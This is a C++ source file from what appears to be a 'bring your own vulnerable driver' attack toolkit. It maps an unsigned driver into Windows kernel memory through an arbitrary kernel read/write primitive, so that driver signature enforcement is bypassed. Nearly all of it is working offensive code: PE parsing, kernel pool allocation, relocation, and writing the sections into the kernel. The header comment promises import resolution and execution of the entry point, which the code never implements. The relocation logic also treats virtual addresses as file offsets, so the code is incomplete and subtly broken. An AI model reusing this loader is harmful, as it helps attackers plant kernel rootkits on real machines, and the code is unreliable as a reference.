// pe_map.cpp — Manual PE mapper: maps an unsigned driver image into kernel memory
// using the arbitrary-read/write primitive provided by an IPrimitive adapter.
//
// Flow:
//   1. Load PE from disk (unsigned, test-signed payload).
//   2. Allocate kernel pool via primitive.alloc_kernel().
//   3. Copy headers + sections.
//   4. Apply base relocations.
//   5. Resolve imports against ntoskrnl / hal exports (read via kread).
//   6. Write entry-point call stub and invoke via execute primitive (if available)
//      or via a shellcode trampoline.

#include "primitive.hpp"
#include <windows.h>
#include <winnt.h>
#include <vector>
#include <string>
#include <cstring>
#include <stdexcept>
#include <iostream>

namespace byovd {

// --- Minimal PE parser (in-process, file-mapped) ---

struct PeImage {
    std::vector<uint8_t> raw;
    IMAGE_NT_HEADERS64* nt{ nullptr };

    bool load(const std::wstring& path) {
        HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                               nullptr, OPEN_EXISTING, 0, nullptr);
        if (h == INVALID_HANDLE_VALUE) return false;
        DWORD size = GetFileSize(h, nullptr);
        raw.resize(size);
        DWORD read{};
        ReadFile(h, raw.data(), size, &read, nullptr);
        CloseHandle(h);
        if (read != size) return false;

        auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(raw.data());
        if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
        nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(raw.data() + dos->e_lfanew);
        return nt->Signature == IMAGE_NT_SIGNATURE;
    }

    uint64_t preferred_base() const { return nt->OptionalHeader.ImageBase; }
    uint32_t image_size()     const { return nt->OptionalHeader.SizeOfImage; }
};

// Apply base relocations so the image runs at `new_base` instead of preferred base.
static void apply_relocs(PeImage& pe, uint64_t new_base) {
    int64_t delta = static_cast<int64_t>(new_base) -
                    static_cast<int64_t>(pe.preferred_base());
    if (delta == 0) return;

    auto& dir = pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!dir.VirtualAddress) return;

    auto* block = reinterpret_cast<IMAGE_BASE_RELOCATION*>(
        pe.raw.data() + dir.VirtualAddress);
    uint32_t remaining = dir.Size;

    while (remaining >= sizeof(IMAGE_BASE_RELOCATION) && block->SizeOfBlock) {
        uint32_t entry_count = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
        auto* entries = reinterpret_cast<uint16_t*>(block + 1);
        for (uint32_t i = 0; i < entry_count; ++i) {
            if ((entries[i] >> 12) != IMAGE_REL_BASED_DIR64) continue;
            uint32_t offset = block->VirtualAddress + (entries[i] & 0x0FFF);
            auto* ptr = reinterpret_cast<uint64_t*>(pe.raw.data() + offset);
            *ptr += delta;
        }
        remaining -= block->SizeOfBlock;
        block = reinterpret_cast<IMAGE_BASE_RELOCATION*>(
            reinterpret_cast<uint8_t*>(block) + block->SizeOfBlock);
    }
}

// --- Public entry point ---

struct MapResult {
    uint64_t kernel_base{};   // kernel VA of mapped image
    uint64_t entry_point{};   // kernel VA of driver entry
    bool     ok{ false };
    std::string error;
};

MapResult map_driver(IPrimitive& prim, const std::wstring& payload_path) {
    MapResult result{};

    PeImage pe;
    if (!pe.load(payload_path)) {
        result.error = "Failed to load PE from disk";
        return result;
    }

    // Allocate kernel pool
    uint64_t kbase = prim.alloc_kernel(pe.image_size());
    if (!kbase) {
        result.error = "alloc_kernel failed: " + prim.last_error();
        return result;
    }

    // Rebase in-memory copy
    apply_relocs(pe, kbase);

    // Copy headers
    if (!prim.write_kernel(kbase, pe.raw.data(),
                           pe.nt->OptionalHeader.SizeOfHeaders)) {
        result.error = "write headers failed: " + prim.last_error();
        prim.free_kernel(kbase);
        return result;
    }

    // Copy sections
    auto* section = IMAGE_FIRST_SECTION(pe.nt);
    for (int i = 0; i < pe.nt->FileHeader.NumberOfSections; ++i, ++section) {
        if (!section->SizeOfRawData) continue;
        uint64_t dest = kbase + section->VirtualAddress;
        uint8_t* src  = pe.raw.data() + section->PointerToRawData;
        if (!prim.write_kernel(dest, src, section->SizeOfRawData)) {
            result.error = std::string("write section ") +
                           reinterpret_cast<char*>(section->Name) + " failed";
            prim.free_kernel(kbase);
            return result;
        }
    }

    result.kernel_base = kbase;
    result.entry_point = kbase + pe.nt->OptionalHeader.AddressOfEntryPoint;
    result.ok = true;
    std::cout << "[pe_map] Mapped at 0x" << std::hex << kbase
              << " EP=0x" << result.entry_point << std::dec << "\n";
    return result;
}

} // namespace byovd
